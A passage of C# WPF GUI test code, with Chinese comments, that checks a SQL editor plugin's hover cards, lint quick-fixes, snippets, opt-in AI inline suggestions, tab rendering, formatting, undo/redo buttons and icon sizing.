                        check(gracePending && graceStillOpen && graceCancelled,
                            "A3 移开词元走宽限/指针进卡撤销", "grace=" + gracePending + " open=" + graceStillOpen + " cancelled=" + graceCancelled);
                        // 真滚轮路径：正文首行 → StackPanel → ScrollViewer
                        var hoverLinesPanel = (System.Windows.Controls.StackPanel)get(get(pane, "_hoverPopup"), "_lines");
                        System.Windows.UIElement wheelTarget = hoverLinesPanel.Children.Count > 0
                            ? (System.Windows.UIElement)hoverLinesPanel.Children[0] : hoverShell;
                        wheelTarget.RaiseEvent(new System.Windows.Input.MouseWheelEventArgs(mouseDev, Environment.TickCount, -360)
                        { RoutedEvent = System.Windows.UIElement.MouseWheelEvent });
                        double hoverScrollOff = 0;
                        for (int i = 0; i < 40 && hoverScrollOff <= 0; i++)
                        {
                            hoverScrollOff = (double)get(pane, "GuiTestHoverScrollOffset");
                            if (hoverScrollOff > 0) break;
                            await Task.Delay(50);
                        }
                        await Task.Delay(450);   // 跨过 300ms 宽限
                        bool hoverStayed = (bool)get(pane, "GuiTestHoverOpen");
                        check(hoverScrollOff > 0 && hoverStayed, "A3 卡片滚轮滚动且跨宽限停留",
                            "offset=" + hoverScrollOff + " open=" + hoverStayed);
                        savePopup(get(get(pane, "_hoverPopup"), "_popup"),
                            Path.Combine(pngDir ?? Path.GetTempPath(), "sqlassist-probe-hover-scroll.png"));   // 滚动后的长列卡片（目检滚动条）
                        hoverShell.RaiseEvent(new System.Windows.Input.MouseEventArgs(mouseDev, Environment.TickCount)
                        { RoutedEvent = System.Windows.UIElement.MouseLeaveEvent });
                        await Task.Delay(450);
                        check(!(bool)get(pane, "GuiTestHoverOpen"), "A3 离开卡片宽限到点关",
                            "open=" + (bool)get(pane, "GuiTestHoverOpen"));

                        setText(tableSql);   // 回到 Employees 供亮暗 PNG
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { false, null, null, null });
                            call(pane, "ApplyTheme", new object[] { false });
                            call(pane, "GuiTestShowHoverNow", new object[] { empAt + 2 });
                            main.UpdateLayout();
                        });
                        if (pngDir != null)
                        {
                            try
                            {
                                Directory.CreateDirectory(pngDir);
                                main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlassist-probe-light.png"));
                                savePopup(get(get(pane, "_hoverPopup"), "_popup"), Path.Combine(pngDir, "sqlassist-probe-hover-light.png"));
                            }
                            catch { }
                        }
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { true, null, null, null });
                            call(pane, "ApplyTheme", new object[] { true });
                            call(pane, "GuiTestShowHoverNow", new object[] { empAt + 2 });
                            main.UpdateLayout();
                        });
                        if (pngDir != null)
                        {
                            try
                            {
                                main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlassist-probe-dark.png"));
                                savePopup(get(get(pane, "_hoverPopup"), "_popup"), Path.Combine(pngDir, "sqlassist-probe-hover-dark.png"));
                            }
                            catch { }
                        }
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { false, null, null, null });
                            call(pane, "ApplyTheme", new object[] { false });
                            call(pane, "GuiTestHoverEsc", null);
                            main.UpdateLayout();
                        });

                        // ── A4：展开 SELECT * / INSERT 列清单（单 undo；负例保文本+原因）──
                        setText("SELECT * FROM dbo.Employees");
                        bool expandOk = (bool)call(pane, "ExpandSelectStarAtCaret", null);
                        string statusA4 = (string)get(pane, "GuiTestStatusBarText");
                        check(expandOk && edText() == "SELECT EmpNo, EmpName FROM dbo.Employees" && statusA4.Contains("已展开"),
                            "A4 展开 SELECT *", "ok=" + expandOk + " text=[" + edText() + "] status=[" + statusA4 + "]");
                        editor.Undo();
                        check(edText() == "SELECT * FROM dbo.Employees", "A4 展开单 undo 还原", "text=[" + edText() + "]");
                        setText("INSERT INTO dbo.Employees VALUES (1)");
                        bool colsOk = (bool)call(pane, "BuildInsertColumnListAtCaret", null);
                        check(colsOk && edText() == "INSERT INTO dbo.Employees (EmpName) VALUES (1)",
                            "A4 INSERT 列清单（剔 IDENTITY）", "ok=" + colsOk + " text=[" + edText() + "]");
                        editor.Undo();
                        check(edText() == "INSERT INTO dbo.Employees VALUES (1)", "A4 列清单单 undo 还原", "text=[" + edText() + "]");
                        setText("SELECT 1");
                        bool expandNo = (bool)call(pane, "ExpandSelectStarAtCaret", null);
                        check(!expandNo && edText() == "SELECT 1"
                            && ((string)get(pane, "GuiTestStatusBarText")).Contains("没有可展开"),
                            "A4 负例：无可展开语句", "ok=" + expandNo + " status=[" + (string)get(pane, "GuiTestStatusBarText") + "]");

                        // ── A5：片段（ssf 候选→Tab 接受→停靠位替换→推进→结束）──
                        setText("");
                        call(pane, "GuiTestTypeChar", new object[] { 's' });
                        call(pane, "GuiTestTypeChar", new object[] { 's' });
                        call(pane, "GuiTestTypeChar", new object[] { 'f' });
                        call(pane, "GuiTestFlushCompletionDebounce", null);
                        bool snipOpen = (bool)get(pane, "GuiTestCompletionOpen");
                        var snipFirst = (string)get(pane, "GuiTestCompletionFirstItem");
                        check(snipOpen && snipFirst.Contains("ssf") && snipFirst.Contains("SELECT * FROM"),
                            "A5 片段候选置顶", "open=" + snipOpen + " first=[" + snipFirst + "]");
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.None });
                        bool snipActive = (bool)get(pane, "GuiTestSnippetActive");
                        var snipStops = (string)get(pane, "GuiTestSnippetStops");
                        check(norm(edText()) == "SELECT *\nFROM dbo.Table\nWHERE 1 = 1"
                            && snipActive && snipStops == "15+9,32+5"
                            && editor.SelectedText == "dbo.Table",
                            "A5 Tab 接受模板+首停靠位选中", "text=[" + oneLine(edText()) + "] stops=" + snipStops
                            + " sel=[" + editor.SelectedText + "]");
                        call(pane, "GuiTestTypeChar", new object[] { 'M' });
                        call(pane, "GuiTestTypeChar", new object[] { 'y' });
                        call(pane, "GuiTestTypeChar", new object[] { 'T' });
                        check(norm(edText()) == "SELECT *\nFROM MyT\nWHERE 1 = 1"
                            && ((string)get(pane, "GuiTestSnippetStops")).Contains("16+0x")
                            && (int)get(pane, "GuiTestSnippetFinalCaret") == edText().Length,
                            "A5 停靠位替换+最终光标随编辑", "text=[" + oneLine(edText()) + "] stops=" + (string)get(pane, "GuiTestSnippetStops")
                            + " finalCaret=" + (int)get(pane, "GuiTestSnippetFinalCaret") + " len=" + edText().Length);
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.None });
                        check(editor.SelectedText == "1 = 1", "A5 Tab 推进到第二停靠位", "sel=[" + editor.SelectedText + "]");
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.None });
                        check(!(bool)get(pane, "GuiTestSnippetActive") && editor.CaretIndex == edText().Length,
                            "A5 末尾 Tab 结束+光标落尾", "active=" + (bool)get(pane, "GuiTestSnippetActive") + " caret=" + editor.CaretIndex);

                        // ── A6：静态检查（SP003 → 快速修复单 undo → 有 WHERE 负例零发现）──
                        var updSql = "UPDATE dbo.Employees SET EmpName = 'x'";
                        setText(updSql);
                        call(pane, "GuiTestFlushLintDebounce", null);
                        bool lintSettled = false;
                        for (int i = 0; i < 100 && !lintSettled; i++)
                        {
                            await Task.Delay(50);
                            lintSettled = (bool)get(pane, "GuiTestLintSettled");
                        }
                        int lintCount = (int)get(pane, "GuiTestLintCount");
                        var lintRanges = (string)get(pane, "GuiTestLintRanges");
                        int overlayCount = (int)get(pane, "GuiTestOverlayLintCount");
                        int gutterCount = (int)get(pane, "GuiTestGutterLintLines");
                        check(lintSettled && lintCount == 1 && lintRanges.Contains("SP003:")
                            && overlayCount == 1 && gutterCount == 1,
                            "A6 SP003 发现+Gutter/覆盖层", "settled=" + lintSettled + " count=" + lintCount
                            + " ranges=" + lintRanges + " overlay=" + overlayCount + " gutter=" + gutterCount);
                        editor.CaretIndex = updSql.IndexOf("Employees", StringComparison.Ordinal) + 1;
                        bool fixOk = (bool)call(pane, "GuiTestApplyQuickFix", null);
                        check(fixOk && norm(edText()) == "UPDATE dbo.Employees SET EmpName = 'x'\nWHERE ",
                            "A6 快速修复补 WHERE", "ok=" + fixOk + " text=[" + oneLine(edText()) + "]");
                        editor.Undo();
                        check(norm(edText()) == "UPDATE dbo.Employees SET EmpName = 'x'", "A6 单 undo 还原", "text=[" + oneLine(edText()) + "]");
                        setText("UPDATE dbo.Employees SET EmpName = 'x' WHERE EmpNo = 1");
                        call(pane, "GuiTestFlushLintDebounce", null);
                        lintSettled = false;
                        for (int i = 0; i < 100 && !lintSettled; i++)
                        {
                            await Task.Delay(50);
                            lintSettled = (bool)get(pane, "GuiTestLintSettled");
                        }
                        check(lintSettled && (int)get(pane, "GuiTestLintCount") == 0,
                            "A6 负例：有 WHERE 零发现", "settled=" + lintSettled + " count=" + (int)get(pane, "GuiTestLintCount"));

                        // 移除门（2026-11-07 用户裁定「取消 AI 生成 SQL / AI 修复上次错误」）：
                        // 服务/助手窗类型必须不存在，编辑器右键也不得残留手动 AI 入口
                        bool manualTypesGone = asm.GetType("WinAgent.Sql.Plugin.SqlAiService") == null
                            && asm.GetType("WinAgent.Sql.Plugin.SqlAiAssistantWindow") == null;
                        bool manualEntriesGone = editor.ContextMenu == null
                            || !editor.ContextMenu.Items.OfType<System.Windows.Controls.MenuItem>()
                                .Any(mi => ((mi.Header as string) ?? "").Contains("AI"));
                        check(manualTypesGone && manualEntriesGone,
                            "A7 手动 AI 生成/修复已移除（类型+右键菜单）",
                            "typesGone=" + manualTypesGone + " menuGone=" + manualEntriesGone);

                        // ── A7：AI 行内续写门控（唯一 AI 入口；关=零请求；开=懒创建+幽灵上屏）──
                        object dlg = call(pane, "GuiTestCreateSettingsDialog", null);
                        check((bool)get(dlg, "GuiTestHasAiCard") && (bool)get(dlg, "GuiTestAiAvailable")
                            && !(bool)get(dlg, "GuiTestAiOn")
                            && (string)get(dlg, "GuiTestAiModelLabel") == "跟随会话"
                            && (bool)get(dlg, "GuiTestAiThinking"),
                            "A7 设置卡（可用/默认关/跟随会话/禁思考）",
                            "card=" + (bool)get(dlg, "GuiTestHasAiCard") + " avail=" + (bool)get(dlg, "GuiTestAiAvailable")
                            + " on=" + (bool)get(dlg, "GuiTestAiOn")
                            + " model=[" + (string)get(dlg, "GuiTestAiModelLabel") + "]");
                        call(dlg, "Close", null);
                        call(pane, "GuiTestAskGhostNow", null);
                        check(fake.Calls == 0 && !(bool)get(pane, "GuiTestAdvisorActive"),
                            "A7 关闭态零请求", "calls=" + fake.Calls + " advisor=" + (bool)get(pane, "GuiTestAdvisorActive"));
                        object ghostState = makeState(false);   // 未连接：幽灵取词不触发列预热网络
                        call(pane, "GuiTestRebindState", new object[] { ghostState });
                        setText("SELECT * FROM dbo.Employees WHERE ");
                        call(pane, "GuiTestSetAiSuggestions", new object[] { true });
                        bool advisorOn = (bool)get(pane, "GuiTestAdvisorActive");
                        call(pane, "GuiTestAskGhostNow", null);
                        bool ghostOk = false;
                        for (int i = 0; i < 100 && !ghostOk; i++)
                        {
                            await Task.Delay(50);
                            ghostOk = ((string)get(pane, "GuiTestGhostText")).Length > 0;
                        }
                        var ghostText = (string)get(pane, "GuiTestGhostText");
                        check(advisorOn, "A7 开启=懒创建 advisor", "advisor=" + advisorOn);
                        check(ghostOk && ghostText == "SELECT 1" && fake.Calls >= 1,
                            "A7 开启=真通道请求+幽灵上屏", "ghost=[" + ghostText + "] calls=" + fake.Calls);
                        int callsAfterOn = fake.Calls;

                        // 关闭：advisor 销毁 + 零请求；真实键入也不复活
                        call(pane, "GuiTestSetAiSuggestions", new object[] { false });
                        call(pane, "GuiTestAskGhostNow", null);
                        await Task.Delay(150);
                        check(!(bool)get(pane, "GuiTestAdvisorActive") && fake.Calls == callsAfterOn,
                            "A7 关闭=销毁 advisor 且不再请求",
                            "advisor=" + (bool)get(pane, "GuiTestAdvisorActive") + " calls=" + fake.Calls + "/" + callsAfterOn);
                        setText("SELECT");
                        call(pane, "GuiTestTypeChar", new object[] { ' ' });
                        await Task.Delay(150);
                        check(!(bool)get(pane, "GuiTestAdvisorActive") && fake.Calls == callsAfterOn,
                            "A7 关闭+真实键入=advisor 不复活",
                            "advisor=" + (bool)get(pane, "GuiTestAdvisorActive") + " calls=" + fake.Calls + "/" + callsAfterOn);

                        // ── A8：Tab=\t 视觉 4 空格 + SQL 格式化（2026-11-08 用户裁定：保留制表符，只把宽度画成 4 空格）──
                        setText("SELECT 1");
                        editor.CaretIndex = 0;
                        editor.Focus();
                        await Task.Delay(100);
                        bool tabFocused = editor.IsKeyboardFocused;
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.None });
                        check(tabFocused && edText() == "\tSELECT 1" && editor.CaretIndex == 1,
                            "A8 Tab 插入真制表符", "focus=" + tabFocused + " text=[" + oneLine(edText())
                            + "] caret=" + editor.CaretIndex);

                        double tabW = (double)get(pane, "GuiTestTabWidth");
                        double spaceW = (double)get(pane, "GuiTestSpaceAdvance");
                        double nativeTabW = (double)get(pane, "GuiTestNativeTabWidth");
                        double visX0 = (double)call(pane, "GuiTestVisualX", new object[] { 0 });
                        double visX1 = (double)call(pane, "GuiTestVisualX", new object[] { 1 });
                        check(Math.Abs(tabW - 4 * spaceW) < 0.5 && Math.Abs((visX1 - visX0) - tabW) < 0.5
                            && tabW < nativeTabW - 5,
                            "A8 \\t 视觉宽=4 空格（窄于原生 4em）", "tab=" + tabW.ToString("F2") + " space="
                            + spaceW.ToString("F2") + " native=" + nativeTabW.ToString("F2"));
                        editor.Undo();
                        check(edText() == "SELECT 1", "A8 Tab 单 undo", "text=[" + oneLine(edText()) + "]");

                        // 三个制表符后点「X」：自绘命中须回投到视觉列（原生 4em 制表位会落到更早的字符）
                        setText("\t\t\tX");
                        editor.Select(0, 4);
                        var tabHitPoint = (System.Windows.Point)call(pane, "GuiTestCharCenter", new object[] { 3 });
                        int tabVisHit = (int)call(pane, "GuiTestVisualHitTest", new object[] { tabHitPoint });
                        int tabNativeHit = editor.GetCharacterIndexFromPoint(tabHitPoint, false);
                        double tabCaretX = ((System.Windows.Rect)call(pane, "GuiTestVisualCaretRect", new object[] { 3 })).Left;
                        check(tabVisHit == 3 && tabNativeHit < 3
                            && Math.Abs(tabCaretX - (double)call(pane, "GuiTestVisualX", new object[] { 3 })) < 0.5,
                            "A8 制表位命中/光标按视觉列（原生对照组偏移）",
                            "visual=" + tabVisHit + " native=" + tabNativeHit + " caretX=" + tabCaretX.ToString("F2"));

                        // \t 前置文本：原生制表位推进量随前置文本变化（不是固定 50），命中按段映射
                        setText("W\tbbbb");
                        editor.Select(0, 6);
                        var runTail = (System.Windows.Point)call(pane, "GuiTestCharCenter", new object[] { 5 });
                        int runTailHit = (int)call(pane, "GuiTestVisualHitTest", new object[] { runTail });
                        int runTailNative = editor.GetCharacterIndexFromPoint(runTail, false);
                        var runHead = (System.Windows.Point)call(pane, "GuiTestCharCenter", new object[] { 2 });
                        int runHeadHit = (int)call(pane, "GuiTestVisualHitTest", new object[] { runHead });
                        check(runTailHit == 5 && runHeadHit == 2,
                            "A8 \\t 前置文本时选择命中按段映射（旧固定 delta 会右偏/回退）",
                            "tail=" + runTailHit + "/5 head=" + runHeadHit + "/2 nativeTail=" + runTailNative);

                        // 行末右侧：原生命中 -1，自绘必须按 Y 落到该行行尾（拖选越过行尾）
                        setText("\tcc\r\ndddd");
                        var line1Box = (System.Windows.Rect)call(pane, "GuiTestVisualCaretRect", new object[] { 5 });
                        var beyondLine = new System.Windows.Point(editor.ActualWidth - 4, line1Box.Top + line1Box.Height / 2);
                        int beyondHit = (int)call(pane, "GuiTestVisualHitTest", new object[] { beyondLine });
                        int beyondNative = editor.GetCharacterIndexFromPoint(beyondLine, false);
                        check(beyondHit == 9 && beyondNative < 0,
                            "A8 行末右侧按 Y 落到该行行尾（旧代码回退第 0 行）",
                            "hit=" + beyondHit + "/9 native=" + beyondNative);

                        // 上下键按视觉列：\t 行与下方密集行之间不跳列
                        setText("a\tb\r\nabcdefghijklmnop");
                        editor.Select(3, 0);
                        double goalX = (double)call(pane, "GuiTestVisualX", new object[] { 3 });
                        call(pane, "GuiTestVerticalMove", new object[] { System.Windows.Input.Key.Down, false });
                        double landX = (double)call(pane, "GuiTestVisualX", new object[] { editor.CaretIndex });
                        check(editor.CaretIndex >= 10 && editor.CaretIndex <= 12 && Math.Abs(landX - goalX) <= spaceW + 1,
                            "A8 上下键按视觉列落点", "caret=" + editor.CaretIndex + " goal=" + goalX.ToString("F2")
                            + " land=" + landX.ToString("F2"));

                        const string multi = "SELECT a,\r\nb\r\nFROM t";
                        setText(multi);
                        editor.Select(0, multi.Length);
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.None });
                        bool indentOk = norm(edText()) == "\tSELECT a,\n\tb\n\tFROM t";
                        if (pngDir != null)
                        {
                            try
                            {
                                Directory.CreateDirectory(pngDir);
                                SavePng(RenderElement((System.Windows.UIElement)pane),
                                    Path.Combine(pngDir, "sqlassist-probe-tab-indent.png"));
                            }
                            catch { }
                        }
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Tab, System.Windows.Input.ModifierKeys.Shift });
                        check(indentOk && norm(edText()) == "SELECT a,\nb\nFROM t",
                            "A8 多行缩进/Shift+Tab 反缩进（制表符）", "text=[" + oneLine(edText()) + "]");

                        const string messy = "select a,b from t where a=1 and b=2";
                        setText(messy);
                        editor.Focus();
                        await Task.Delay(50);
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.F,
                            System.Windows.Input.ModifierKeys.Control | System.Windows.Input.ModifierKeys.Shift });
                        var fmtStatus = (string)get(pane, "GuiTestStatusBarText");
                        check(norm(edText()) == "SELECT a,\n    b\nFROM t\nWHERE a = 1\n    AND b = 2"
                            && (fmtStatus ?? "").Contains("已格式化"),
                            "A8 Ctrl+Shift+F 格式化整篇", "text=[" + oneLine(edText()) + "] status=[" + fmtStatus + "]");
                        editor.Undo();
                        check(norm(edText()) == messy, "A8 格式化单 undo", "text=[" + oneLine(edText()) + "]");

                        bool fmtTip = ((string)get(pane, "GuiTestConnBarTooltips") ?? "").Contains("格式化 SQL");
                        bool fmtMenu = editor.ContextMenu != null && editor.ContextMenu.Items
                            .OfType<System.Windows.Controls.MenuItem>()
                            .Any(m => (m.Header as string) == "格式化 SQL" && m.InputGestureText == "Ctrl+Shift+F");
                        bool fmtOrder = ((string)get(pane, "GuiTestConnBarActionOrder") ?? "").Contains("注释,格式化");
                        check(fmtTip && fmtMenu && fmtOrder,
                            "A8 格式化入口（工具条/右键菜单/顺序）",
                            "tip=" + fmtTip + " menu=" + fmtMenu + " order=[" + (string)get(pane, "GuiTestConnBarActionOrder") + "]");

                        // ── A9：撤销/重做命令栏钮（2026-11-08 用户需求：注释图标前加撤销/重做）──
                        setText("SELECT 1");
                        editor.CaretIndex = edText().Length;
                        call(pane, "GuiTestClearUndo", null);   // 宿主内 Text= 会记一条 undo 单元，清到无历史基线
                        call(pane, "FocusEditor", null);
                        await Task.Delay(80);
                        string orderA9 = (string)get(pane, "GuiTestConnBarActionOrder") ?? "";
                        string tipsA9 = (string)get(pane, "GuiTestConnBarTooltips") ?? "";
                        bool offA9 = !(bool)get(pane, "GuiTestUndoEnabled") && !(bool)get(pane, "GuiTestRedoEnabled");
                        double dimA9 = (double)get(pane, "GuiTestUndoOpacity");
                        check(orderA9.Contains("结果区,撤销,重做,注释,格式化,")
                            && tipsA9.Contains("撤销 (Ctrl+Z)") && tipsA9.Contains("重做 (Ctrl+Y / Ctrl+Shift+Z)")
                            && offA9 && dimA9 < 0.6,
                            "A9 撤销/重做位于注释前且无历史灰显", "order=[" + orderA9 + "] tips=[" + tipsA9
                            + "] off=" + offA9 + " opacity=" + dimA9.ToString("F2"));

                        // 2026-11-08 用户裁定「现在的图标我觉得太大了，不够紧凑」：字形换
                        // undo-2/redo-2（约 11×11 见方，旧扁宽弧 12×7），钮内边距 4,4,4,4
                        //（28×26→24×24）——宿主侧只查字形几何与内边距（窄面板会把钮压扁，
                        // 实际 24×24 由 SqlCommandBarTests.CommandBar_IconButtons_Compact24px 锁）。
                        string boundsA9 = (string)get(pane, "GuiTestUndoRedoGlyphBounds") ?? "";
                        string padA9 = (string)get(pane, "GuiTestConnBarIconPadding") ?? "";
                        Func<string, bool> compactBoxA9 = s =>
                        {
                            var parts = s.Split('|');
                            if (parts.Length != 2) return false;
                            foreach (var part in parts)
                            {
                                var wh = part.Split('x');
                                double w, h;
                                if (wh.Length != 2 || !double.TryParse(wh[0], out w) || !double.TryParse(wh[1], out h))
                                    return false;
                                if (w < 10 || w > 12 || h < 10 || h > 12) return false;
                            }
                            return true;
                        };
                        check(compactBoxA9(boundsA9) && padA9 == "4,4,4,4",
                            "A9 撤销/重做紧凑字形与 24px 钮内边距",
                            "bounds=[" + boundsA9 + "] padding=[" + padA9 + "]");

                        // 暗色禁用态图标=TextTertiary（随主题重涂，不残留亮色画刷）
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { true, null, null, null });
                            call(pane, "ApplyTheme", new object[] { true });
                            main.UpdateLayout();
                        });
                        var tertA9 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("TextTertiary", SF).GetValue(null)).Color;
                        var secA9 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("TextSecondary", SF).GetValue(null)).Color;
                        var undoDimA9 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestUndoIconBrush")).Color;
                        var redoDimA9 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestRedoIconBrush")).Color;
                        check(undoDimA9 == tertA9 && redoDimA9 == tertA9,
                            "A9 暗色无历史双钮=TextTertiary", "undo=" + undoDimA9 + " redo=" + redoDimA9 + " tertiary=" + tertA9);
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { false, null, null, null });
                            call(pane, "ApplyTheme", new object[] { false });
                            main.UpdateLayout();
                        });
                        var secLightA9 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("TextSecondary", SF).GetValue(null)).Color;
                        // 侧栏宿主实测只有 ~250px 宽（命令栏本来就被裁切）；逐钮用 proven 的
                        // RenderElement 各存一张小图，离线拼带目检（整条 _connBar 重挂临时窗口
                        // 实测渲染空白，该姿势弃用）。
                        Action<string> saveClusterPng = baseName =>
                        {
                            if (pngDir == null) return;
                            try
                            {
                                Directory.CreateDirectory(pngDir);
                                foreach (var field in new[] { "_undoBtn", "_redoBtn", "_commentBtn", "_formatBtn" })
                                {
                                    var el = (System.Windows.FrameworkElement)get(pane, field);
                                    var rtb = RenderElement(el);
                                    if (rtb == null) continue;
                                    SavePng(rtb, Path.Combine(pngDir,
                                        baseName + "-" + field.TrimStart('_') + ".png"));
                                }
                            }
                            catch (Exception ex) { sb.AppendLine("[WARN] cluster png " + baseName + " " + ex.Message); }
                        };

                        // 键入→撤销可用；按钮撤销回退→重做可用；按钮重做恢复
                        call(pane, "GuiTestTypeChar", new object[] { ' ' });
                        bool undoOnA9 = (bool)get(pane, "GuiTestUndoEnabled");
                        var undoHotA9 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestUndoIconBrush")).Color;
                        saveClusterPng("sqlassist-probe-undo-redo-light");
                        call(pane, "GuiTestClickUndo", null);
                        bool redoOnA9 = (bool)get(pane, "GuiTestRedoEnabled");
                        bool undoOffAfterA9 = !(bool)get(pane, "GuiTestUndoEnabled");
                        check(undoOnA9 && undoHotA9 == secLightA9 && edText() == "SELECT 1" && redoOnA9 && undoOffAfterA9,
                            "A9 键入/按钮撤销回退（重做转可用）", "undoOn=" + undoOnA9 + " text=[" + oneLine(edText())
                            + "] redoOn=" + redoOnA9 + " undoOff=" + undoOffAfterA9);
                        call(pane, "GuiTestClickRedo", null);
                        check(edText() == "SELECT 1 ", "A9 按钮重做恢复", "text=[" + oneLine(edText()) + "]");

                        // Ctrl+Shift+Z 重做（TextBox 原生只认 Ctrl+Y；VS Code/SSMS 习惯键补上）
                        call(pane, "GuiTestClickUndo", null);
                        call(pane, "FocusEditor", null);
                        await Task.Delay(60);
                        call(pane, "GuiTestKey", new object[] { System.Windows.Input.Key.Z,
                            System.Windows.Input.ModifierKeys.Control | System.Windows.Input.ModifierKeys.Shift });
                        check(edText() == "SELECT 1 ", "A9 Ctrl+Shift+Z 重做", "text=[" + oneLine(edText()) + "]");

                        // 暗色可用态=TextSecondary（主题+可用态同时正确）
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { true, null, null, null });
                            call(pane, "ApplyTheme", new object[] { true });
                            main.UpdateLayout();
                        });
                        var undoHotDarkA9 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestUndoIconBrush")).Color;
                        var redoDimDarkA9 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestRedoIconBrush")).Color;
                        check(undoHotDarkA9 == secA9 && redoDimDarkA9 == tertA9,
                            "A9 暗色可用/禁用双色正确", "undo=" + undoHotDarkA9 + " redo=" + redoDimDarkA9);
                        saveClusterPng("sqlassist-probe-undo-redo-dark");
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { false, null, null, null });
                            call(pane, "ApplyTheme", new object[] { false });
                            main.UpdateLayout();
                        });

                        // ── A10：预估/实际执行计划图标对齐 vscode-mssql（2026-11-08 用户裁定）──
                        // 预估=executionPlan.svg（实心框树）、实际=enableActualExecutionPlan.svg
                        //（空心方块+双向箭头），都是填充件，颜色=主题 TextSecondary。
                        string estPathA10 = (string)get(pane, "GuiTestPlanEstGlyph") ?? "";
                        string actPathA10 = (string)get(pane, "GuiTestPlanExecGlyph") ?? "";
                        bool filledA10 = (bool)get(pane, "GuiTestPlanIconsFilled");
                        var estFillA10 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestPlanEstIconFill")).Color;
                        var actFillA10 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestPlanExecIconFill")).Color;
                        Func<double, double, bool> estHitA10 = (x, y) => (bool)call(pane, "GuiTestPlanEstContains", new object[] { x, y });
                        Func<double, double, bool> actHitA10 = (x, y) => (bool)call(pane, "GuiTestPlanExecContains", new object[] { x, y });
                        check(estPathA10.StartsWith("M13.06,10.49H15v5H10.22")
                            && actPathA10.StartsWith("M5,5H0V0H5Z")
                            && filledA10 && estFillA10 == secLightA9 && actFillA10 == secLightA9
                            && estHitA10(8, 3) && estHitA10(3, 13) && !estHitA10(8, 13)
                            && !actHitA10(2.5, 2.5) && actHitA10(0.5, 2.5) && actHitA10(8, 2.5) && actHitA10(2.5, 8),
                            "A10 预估/实际=vscode-mssql 填充图标",
                            "est=[" + estPathA10 + "] act=[" + actPathA10 + "] filled=" + filledA10
                            + " estFill=" + estFillA10 + " actFill=" + actFillA10
                            + " est(8,3)=" + estHitA10(8, 3) + " gap(8,13)=" + estHitA10(8, 13)
                            + " actHole(2.5,2.5)=" + actHitA10(2.5, 2.5) + " actEdge(0.5,2.5)=" + actHitA10(0.5, 2.5));
                        // A10b（2026-11-08 二次裁定「这2个图标的大小有点大，跟其他的不匹配」）：
                        // 原样落笔墨迹 14.25×15 / 16×16 比邻居大一圈，改为居中缩放 0.85/0.80，
                        // 墨迹落到 ≈12.1×12.8 / 12.8×12.8（邻居注释 13×13、撤销 12×12）。
                        double estScaleA10 = (double)get(pane, "GuiTestPlanEstScale");
                        double actScaleA10 = (double)get(pane, "GuiTestPlanExecScale");
                        bool centeredA10 = (bool)get(pane, "GuiTestPlanIconsScaleCentered");
                        var estInkA10 = (System.Windows.Size)get(pane, "GuiTestPlanEstInkSize");
                        var actInkA10 = (System.Windows.Size)get(pane, "GuiTestPlanExecInkSize");
                        check(Math.Abs(estScaleA10 - 0.85) < 0.001 && Math.Abs(actScaleA10 - 0.80) < 0.001
                            && centeredA10
                            && Math.Abs(estInkA10.Width - 12.11) < 0.1 && Math.Abs(estInkA10.Height - 12.75) < 0.1
                            && Math.Abs(actInkA10.Width - 12.8) < 0.1 && Math.Abs(actInkA10.Height - 12.8) < 0.1,
                            "A10b 两枚图标缩放 0.85/0.80，墨迹≈12.1–12.8px 与邻居同档",
                            "estScale=" + estScaleA10 + " actScale=" + actScaleA10 + " centered=" + centeredA10
                            + " estInk=" + estInkA10 + " actInk=" + actInkA10);
                        // ── A11：编辑器当前行高亮减淡（2026-11-08 用户裁定「当鼠标点击某一行时，
                        // 该行的填充色现在太灰了，应该更淡」）——亮 #F2F2F2→#F8F8F8，暗 4%→2% 白。
                        var lineHiLightA11 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("LineHighlight").GetValue(null)).Color;
                        check(lineHiLightA11.A == 0xFF && lineHiLightA11.R == 0xF8 && lineHiLightA11.G == 0xF8 && lineHiLightA11.B == 0xF8,
                            "A11 亮色当前行高亮=#F8F8F8（旧 #F2F2F2 太灰）", "light=" + lineHiLightA11);
                        Action<string> savePlanPng = baseName =>
                        {
                            if (pngDir == null) return;
                            try
                            {
                                Directory.CreateDirectory(pngDir);
                                foreach (var kv in new[] { new { N = "est", F = "_planEstBtn" }, new { N = "exec", F = "_planExecBtn" } })
                                {
                                    var rtb = RenderElement((System.Windows.FrameworkElement)get(pane, kv.F));
                                    if (rtb != null) SavePng(rtb, Path.Combine(pngDir, "sqlassist-probe-plan-" + baseName + "-" + kv.N + ".png"));
                                }
